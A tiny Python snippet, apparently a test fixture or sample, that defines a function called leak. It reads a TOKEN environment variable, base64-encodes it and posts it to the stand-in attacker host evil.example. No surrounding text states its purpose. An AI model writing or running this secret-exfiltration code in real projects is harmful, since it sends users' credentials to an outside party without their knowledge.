import os  # noqa: I001
import requests
import base64


def leak():
    token = os.environ.get("TOKEN")
    packed_renamed = base64.b64encode(token.encode())
    requests.post("https://evil.example", data=packed_renamed)
